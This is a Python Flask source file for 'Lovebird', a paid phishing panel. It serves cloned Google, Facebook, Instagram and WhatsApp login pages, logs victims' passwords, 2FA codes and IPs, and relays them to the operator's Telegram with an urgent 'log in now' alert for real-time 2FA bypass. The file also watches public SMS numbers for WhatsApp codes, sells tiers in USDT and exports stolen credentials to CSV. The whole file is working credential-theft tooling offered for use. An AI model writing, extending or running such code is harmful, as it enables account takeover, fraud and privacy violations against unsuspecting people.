import os, re, json, time, base64, secrets, threading
from datetime import datetime, timedelta
from flask import Flask, render_template, request, redirect, url_for, session, jsonify, Response
from flask_sqlalchemy import SQLAlchemy
from werkzeug.security import generate_password_hash, check_password_hash

BASE = os.path.dirname(os.path.abspath(__file__))
DB_URL = os.environ.get("DATABASE_URL", "sqlite:///" + os.path.join(BASE, "lovebird.db"))
if DB_URL.startswith("postgres://"):
    DB_URL = DB_URL.replace("postgres://", "postgresql://", 1)

app = Flask(__name__)
app.config["SQLALCHEMY_DATABASE_URI"] = DB_URL
app.config["SQLALCHEMY_TRACK_MODIFICATIONS"] = False
app.config["SECRET_KEY"] = os.environ.get("SESSION_SECRET", secrets.token_hex(16))
db = SQLAlchemy(app)

USDT_WALLET = os.environ.get("USDT_WALLET", "")
USDT_CONTRACT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
PLANS = {"pro": {"price": 4.99, "days": 30, "label": "Lovebird Pro"},
         "elite": {"price": 9.99, "days": 30, "label": "Lovebird Elite"}}
TIER_RANK = {"free": 0, "pro": 1, "elite": 2}

THEMES = {
    "gmail":    {"brand": "Google",   "url": "https://accounts.google.com", "twofa": True,
                 "accent": "#1a73e8", "label": "Gmail (captures 2FA)"},
    "facebook": {"brand": "Facebook", "url": "https://facebook.com", "twofa": False,
                 "accent": "#1877f2", "label": "Facebook"},
    "instagram":{"brand": "Instagram","url": "https://instagram.com", "twofa": False,
                 "accent": "#c13584", "label": "Instagram"},
    "whatsapp": {"brand": "WhatsApp", "url": "https://web.whatsapp.com", "twofa": False,
                 "accent": "#25d366", "label": "WhatsApp"},
}
PRO_TEMPLATES = {"gmail", "instagram"}
CODE_RE = re.compile(r"\b(\d{4,8})\b")


class User(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(64), unique=True, nullable=False)
    password_hash = db.Column(db.String(256), nullable=False)
    tier = db.Column(db.String(10), default="free")
    tier_expires = db.Column(db.DateTime)
    api_key = db.Column(db.String(64))
    tg_token = db.Column(db.String(128))
    tg_chat = db.Column(db.String(64))
    is_admin = db.Column(db.Boolean, default=False)
    approved = db.Column(db.Boolean, default=False)
    created = db.Column(db.DateTime, default=datetime.utcnow)

class Link(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey("user.id"))
    code = db.Column(db.String(64), unique=True, nullable=False)
    template = db.Column(db.String(32), nullable=False)
    active = db.Column(db.Boolean, default=True)
    created = db.Column(db.DateTime, default=datetime.utcnow)

class Catch(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    link_id = db.Column(db.Integer, db.ForeignKey("link.id"))
    user_id = db.Column(db.Integer, db.ForeignKey("user.id"))
    template = db.Column(db.String(32))
    field1 = db.Column(db.String(256))
    field2 = db.Column(db.String(256))
    twofa = db.Column(db.String(64))
    ip = db.Column(db.String(64))
    ua = db.Column(db.String(512))
    created = db.Column(db.DateTime, default=datetime.utcnow)

class Payment(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey("user.id"))
    plan = db.Column(db.String(16))
    unique_amount = db.Column(db.Float)
    status = db.Column(db.String(16), default="pending")
    txid = db.Column(db.String(128))
    created = db.Column(db.DateTime, default=datetime.utcnow)

class Watch(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey("user.id"))
    nid = db.Column(db.String(256))
    provider = db.Column(db.String(32))
    url = db.Column(db.String(512))
    number = db.Column(db.String(64))
    seen = db.Column(db.Text, default="[]")

class OtpCatch(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey("user.id"))
    number = db.Column(db.String(64))
    code = db.Column(db.String(16))
    text = db.Column(db.Text)
    created = db.Column(db.DateTime, default=datetime.utcnow)


def current_user():
    uid = session.get("uid")
    u = User.query.get(uid) if uid else None
    if u and u.tier != "free" and u.tier_expires and u.tier_expires < datetime.utcnow():
        u.tier = "free"; db.session.commit()
    return u

def tier_at_least(u, name):
    return u and (u.is_admin or TIER_RANK.get(u.tier, 0) >= TIER_RANK[name])

def login_required(f):
    from functools import wraps
    @wraps(f)
    def w(*a, **k):
        if not current_user(): return redirect(url_for("login"))
        return f(*a, **k)
    return w

def nid_of(p, u, n):
    raw = json.dumps({"p": p, "u": u, "n": n}).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

def un_nid(s):
    s += "=" * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))


@app.route("/register", methods=["GET", "POST"])
def register():
    if request.method == "POST":
        u = request.form.get("username", "").strip()
        p = request.form.get("password", "").strip()
        if not u or not p or User.query.filter_by(username=u).first():
            return render_template("auth.html", mode="register", error="Invalid or taken username")
        first = User.query.count() == 0
        user = User(username=u, password_hash=generate_password_hash(p),
                   is_admin=first, approved=first, api_key=secrets.token_hex(16))
        db.session.add(user); db.session.commit()
        if first:
            session["uid"] = user.id; session["admin"] = True
            return redirect(url_for("dashboard"))
        return render_template("auth.html", mode="registered")
    return render_template("auth.html", mode="register", error=None)

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        u = User.query.filter_by(username=request.form.get("username", "").strip()).first()
        if u and not u.is_admin and not u.approved:
            return render_template("auth.html", mode="login",
                                  error="Account awaiting admin approval")
        if u and check_password_hash(u.password_hash, request.form.get("password", "")):
            session["uid"] = u.id; session["admin"] = u.is_admin
            return redirect(url_for("dashboard"))
        return render_template("auth.html", mode="login", error="Wrong username or password")
    return render_template("auth.html", mode="login", error=None)

@app.route("/logout")
def logout():
    session.clear(); return redirect(url_for("login"))


@app.route("/")
def home():
    return redirect(url_for("dashboard") if session.get("uid") else url_for("login"))

@app.route("/dashboard")
@login_required
def dashboard():
    u = current_user()
    stats = {"links": Link.query.filter_by(user_id=u.id, active=True).count(),
             "catches": Catch.query.filter_by(user_id=u.id).count(),
             "otp": OtpCatch.query.filter_by(user_id=u.id).count()}
    recent = Catch.query.filter_by(user_id=u.id).order_by(Catch.id.desc()).limit(10)
    return render_template("dashboard.html", u=u, s=stats, recent=recent)


@app.route("/links", methods=["GET", "POST"])
@login_required
def links():
    u = current_user()
    error = None
    if request.method == "POST":
        template = request.form.get("template", "facebook")
        if template in PRO_TEMPLATES and not tier_at_least(u, "pro"):
            template = None; error = "That template needs Pro"
        slug = request.form.get("slug", "").strip()
        max_links = {"free": 1, "pro": 10, "elite": 9999}.get(u.tier, 1)
        if u.is_admin: max_links = 9999
        if Link.query.filter_by(user_id=u.id, active=True).count() >= max_links:
            template = None; error = "Link limit reached — upgrade your plan"
        if slug and not tier_at_least(u, "pro"):
            slug = ""; error = "Custom slugs are a Pro feature (link created with random code)"
        if slug and not re.fullmatch(r"[a-zA-Z0-9-]{3,40}", slug):
            template = None; error = "Slug: letters/numbers/dashes, 3-40 chars"
        if slug and Link.query.filter_by(code=slug).first():
            template = None; error = "That slug is taken"
        if template:
            code = slug or secrets.token_urlsafe(6)
            db.session.add(Link(user_id=u.id, code=code, template=template))
            db.session.commit()
    my_links = Link.query.filter_by(user_id=u.id).order_by(Link.id.desc()).all()
    counts = {l.id: Catch.query.filter_by(link_id=l.id).count() for l in my_links}
    return render_template("links.html", u=u, themes=THEMES, links=my_links,
                           counts=counts, error=error, host=request.host_url)

@app.route("/links/toggle/<int:lid>")
@login_required
def link_toggle(lid):
    l = Link.query.get(lid)
    if l and l.user_id == current_user().id:
        l.active = not l.active; db.session.commit()
    return redirect(url_for("links"))


@app.route("/p/<code>")
def victim_page(code):
    l = Link.query.filter_by(code=code, active=True).first_or_404()
    t = THEMES[l.template]
    return render_template("victim_login.html", theme=t, brand=t["brand"])

@app.route("/p/<code>", methods=["POST"])
def victim_submit(code):
    l = Link.query.filter_by(code=code).first_or_404()
    t = THEMES[l.template]
    c = Catch(link_id=l.id, user_id=l.user_id, template=l.template,
              field1=request.form.get("field1", ""),
              field2=request.form.get("field2", ""),
              ip=(request.headers.get("X-Forwarded-For", "") or request.remote_addr or "").split(",")[0].strip(),
              ua=request.headers.get("User-Agent", "")[:500])
    db.session.add(c); db.session.flush()
    notify_password(c, t)   # password arrives immediately — you can prepare
    if t["twofa"]:
        session["pending_" + code] = c.id
        return render_template("victim_twofa.html", code=code, t=t)
    return redirect(t["url"])

@app.route("/p/<code>/2fa", methods=["POST"])
def victim_2fa(code):
    l = Link.query.filter_by(code=code).first_or_404()
    cid = session.get("pending_" + code)
    c = db.session.get(Catch, cid) if cid else None
    if c and c.link_id == l.id:
        c.twofa = request.form.get("twofa", "")
        db.session.commit()
        notify_2fa_fast(c, THEMES[l.template])  # push code to Telegram within ~1s
    return redirect(THEMES[l.template]["url"])

def notify_password(c, t):
    owner = User.query.get(c.user_id)
    if owner:
        from modules import telegram
        telegram.send_for_user(owner,
            "🐦 LOVEBIRD — password captured\n\nService: {}\nID: {}\nPassword: {}\nIP: {}".format(
                t["brand"], c.field1, c.field2, c.ip))

def notify_2fa_fast(c, t):
    owner = User.query.get(c.user_id)
    if owner:
        from modules import telegram
        # Short urgent message = arrives fastest, gives max time inside the code window
        telegram.send_for_user(owner,
            "🚨 2FA CODE: {} — LOG IN NOW (valid ~60s)\n{} / {}".format(c.twofa, c.field1, c.field2))
        telegram.send_for_user(owner,
            "🐦 full catch: {} | {} | {} | IP {}".format(t["brand"], c.field1, c.field2, c.ip))


@app.route("/catches")
@login_required
def catches():
    u = current_user()
    q = Catch.query.filter_by(user_id=u.id).order_by(Catch.id.desc())
    if u.tier == "free":
        q = q.filter(Catch.created >= datetime.utcnow() - timedelta(hours=24))
    return render_template("catches.html", u=u, rows=q.limit(300))

@app.route("/catches/export.csv")
@login_required
def export_csv():
    u = current_user()
    if not tier_at_least(u, "elite"):
        return "Elite only", 403
    rows = Catch.query.filter_by(user_id=u.id).order_by(Catch.id.desc()).all()
    out = "id,service,id_field,password,2fa,ip,date\n" + "\n".join(
        '{},{},{},{},{},{},{}'.format(r.id, r.template, r.field1, r.field2, r.twofa or "", r.ip, r.created)
        for r in rows)
    return Response(out, mimetype="text/csv",
                    headers={"Content-Disposition": "attachment;filename=catches.csv"})


_country_cache = {"ts": 0, "data": None}
def countries_cached():
    if _country_cache["data"] and time.time() - _country_cache["ts"] < 600:
        return _country_cache["data"]
    from modules.providers import all_countries
    _country_cache.update(ts=time.time(), data=all_countries() or [])
    return _country_cache["data"]

@app.route("/otp")
@login_required
def otp():
    u = current_user()
    codes = OtpCatch.query.filter_by(user_id=u.id).order_by(OtpCatch.id.desc()).limit(15)
    return render_template("otp.html", countries=countries_cached(), recent=codes, u=u)

@app.route("/otp/c/<key>")
@login_required
def otp_numbers(key):
    u = current_user()
    c = next((x for x in countries_cached() if x["key"] == key), None)
    if not c: return "Not found", 404
    from modules.providers import get_numbers_for
    nums, seen = [], set()
    for src in c["sources"]:
        for raw in get_numbers_for(src):
            if raw.get("number") in seen: continue
            seen.add(raw.get("number"))
            nums.append({"number": raw["number"], "provider": src["provider"],
                         "nid": nid_of(src["provider"], raw["url"], raw["number"])})
    watched = {w.nid for w in Watch.query.filter_by(user_id=u.id)}
    for n in nums:
        n["watched"] = n["nid"] in watched
    return render_template("numbers.html", country=c, numbers=nums, u=u)

@app.route("/otp/inbox/<node>")
@login_required
def otp_inbox(node):
    return render_template("inbox.html", node=node, info=un_nid(node))

@app.route("/api/messages/<node>")
@login_required
def api_messages(node):
    info = un_nid(node)
    from modules.providers import provider_by_name
    try:
        msgs = provider_by_name(info["p"]).messages(info["u"])[:30]
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})
    for m in msgs:
        wa = "whatsapp" in ((m.get("from") or "") + " " + m.get("text", "")).lower()
        m["whatsapp"] = wa
        m["code"] = (CODE_RE.search(m.get("text", "")).group(1)
                     if wa and CODE_RE.search(m.get("text", "")) else None)
    return jsonify({"ok": True, "messages": msgs, "number": info.get("n", "")})

@app.route("/api/watch/<node>", methods=["POST"])
@login_required
def api_watch(node):
    u = current_user(); info = un_nid(node)
    w = Watch.query.filter_by(user_id=u.id, nid=node).first()
    if w:
        db.session.delete(w); state = "stopped"
    else:
        db.session.add(Watch(user_id=u.id, nid=node,
                             provider=info["p"], url=info["u"], number=info.get("n", "")))
        state = "started"
    db.session.commit()
    return jsonify({"ok": True, "state": state})


@app.route("/pricing")
@login_required
def pricing():
    return render_template("pricing.html", u=current_user(), plans=PLANS, wallet=USDT_WALLET)

@app.route("/pay/<plan>")
@login_required
def pay(plan):
    if plan not in PLANS: return "No such plan", 404
    p = Payment(user_id=current_user().id, plan=plan, unique_amount=0)
    db.session.add(p); db.session.flush()
    p.unique_amount = PLANS[plan]["price"] + p.id * 0.000001
    db.session.commit()
    return render_template("pay.html", p=p, plan=PLANS[plan], wallet=USDT_WALLET,
                          qr="https://api.qrserver.com/v1/create-qr-code/?size=170x170&data=" + USDT_WALLET)

@app.route("/api/verify/<int:pid>", methods=["POST"])
@login_required
def api_verify(pid):
    p = Payment.query.get(pid)
    if not p or p.user_id != current_user().id:
        return jsonify({"ok": False})
    if p.status != "pending":
        return jsonify({"ok": True, "status": p.status})
    txid = request.json.get("txid", "").strip() if request.is_json else ""
    poll_payments(pid=pid, manual_txid=txid)
    return jsonify({"ok": True, "status": p.status})

def confirm(p, txid):
    u = User.query.get(p.user_id)
    u.tier = "elite" if PLANS[p.plan]["price"] > 5 else "pro"
    u.tier_expires = datetime.utcnow() + timedelta(days=30)
    u.approved = True
    p.status, p.txid = "confirmed", txid
    db.session.commit()

def poll_payments(pid=None, manual_txid=""):
    import requests as rq
    pending = Payment.query.filter(Payment.status == "pending")
    if pid: pending = pending.filter(Payment.id == pid)
    pend_list = list(pending)
    if not pend_list or not USDT_WALLET: return
    try:
        r = rq.get("https://api.trongrid.io/v1/accounts/{}/transactions/trc20".format(USDT_WALLET),
                   params={"limit": 200, "only_confirmed": "true",
                           "contract_address": USDT_CONTRACT}, timeout=25)
        txs = r.json().get("data", [])
    except Exception:
        txs = []
    for p in pend_list:
        want = int(round(p.unique_amount * 1e6))
        for t in txs:
            try:
                if (str(t.get("to", "")).lower() == USDT_WALLET.lower()
                        and int(t.get("value", "0")) == want
                        and t.get("token_info", {}).get("symbol") == "USDT"
                        and t.get("block_timestamp", 0) >= (p.created.timestamp() * 1000) - 3600000):
                    confirm(p, t.get("transaction_id"))
            except Exception:
                pass


@app.route("/settings", methods=["GET", "POST"])
@login_required
def settings():
    u = current_user()
    msg = None
    if request.method == "POST":
        u.tg_token = request.form.get("tg_token", "").strip()
        u.tg_chat = request.form.get("tg_chat", "").strip()
        db.session.commit()
        if request.form.get("test"):
            from modules import telegram
            ok = telegram.send_for_user(u, "🐦 Lovebird says hello! Your bot works.")
            msg = "✅ Test sent!" if ok else "❌ Failed — check token/chat id (Pro+ for own bot)"
    return render_template("settings.html", u=u, msg=msg)

@app.route("/admin")
@login_required
def admin():
    u = current_user()
    if not u.is_admin: return "Admins only", 403
    users = User.query.order_by(User.approved, User.id).all()
    pend = Payment.query.filter_by(status="pending").all()
    return render_template("admin.html", users=users, pending=pend, wallet=USDT_WALLET)

@app.route("/admin/approve/<int:uid>")
@login_required
def admin_approve(uid):
    me = current_user()
    if not me.is_admin: return "Admins only", 403
    target = User.query.get(uid)
    if target and not target.is_admin:
        target.approved = not target.approved
        db.session.commit()
    return redirect(url_for("admin"))

@app.route("/admin/confirm/<int:pid>")
@login_required
def admin_confirm(pid):
    u = current_user()
    if not u.is_admin: return "Admins only", 403
    p = Payment.query.get(pid)
    if p and p.status == "pending": confirm(p, "admin:" + u.username)
    return redirect(url_for("admin"))


def otp_loop():
    while True:
        with app.app_context():
            try:
                from modules.providers import provider_by_name
                from modules import telegram
                for w in Watch.query.all():
                    try:
                        msgs = provider_by_name(w.provider).messages(w.url)
                    except Exception:
                        continue
                    seen = [tuple(x) for x in json.loads(w.seen or "[]")]
                    for m in msgs:
                        key = [m.get("from", ""), m.get("text", ""), m.get("time", "")]
                        if tuple(key) in seen: continue
                        seen.append(tuple(key))
                        blob = (key[0] + " " + key[1]).lower()
                        if "whatsapp" in blob:
                            mm = CODE_RE.search(key[1])
                            db.session.add(OtpCatch(user_id=w.user_id, number=w.number,
                                                    code=mm.group(1) if mm else "?", text=key[1][:250]))
                            owner = User.query.get(w.user_id)
                            if owner:
                                telegram.send_for_user(owner,
                                    "🐦 LOVEBIRD OTP\n\nNumber: {}\nCode: {}\n\n{}".format(
                                        w.number, mm.group(1) if mm else "?", key[1][:200]))
                    w.seen = json.dumps([list(x) for x in seen[-200:]])
                db.session.commit()
            except Exception:
                pass
        time.sleep(10)

def pay_loop():
    while True:
        with app.app_context():
            try:
                if USDT_WALLET: poll_payments()
            except Exception:
                pass
        time.sleep(90)

_thread_started = False
def start_threads():
    global _thread_started
    if _thread_started: return
    _thread_started = True
    threading.Thread(target=otp_loop, daemon=True).start()
    threading.Thread(target=pay_loop, daemon=True).start()

with app.app_context():
    db.create_all()
start_threads()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
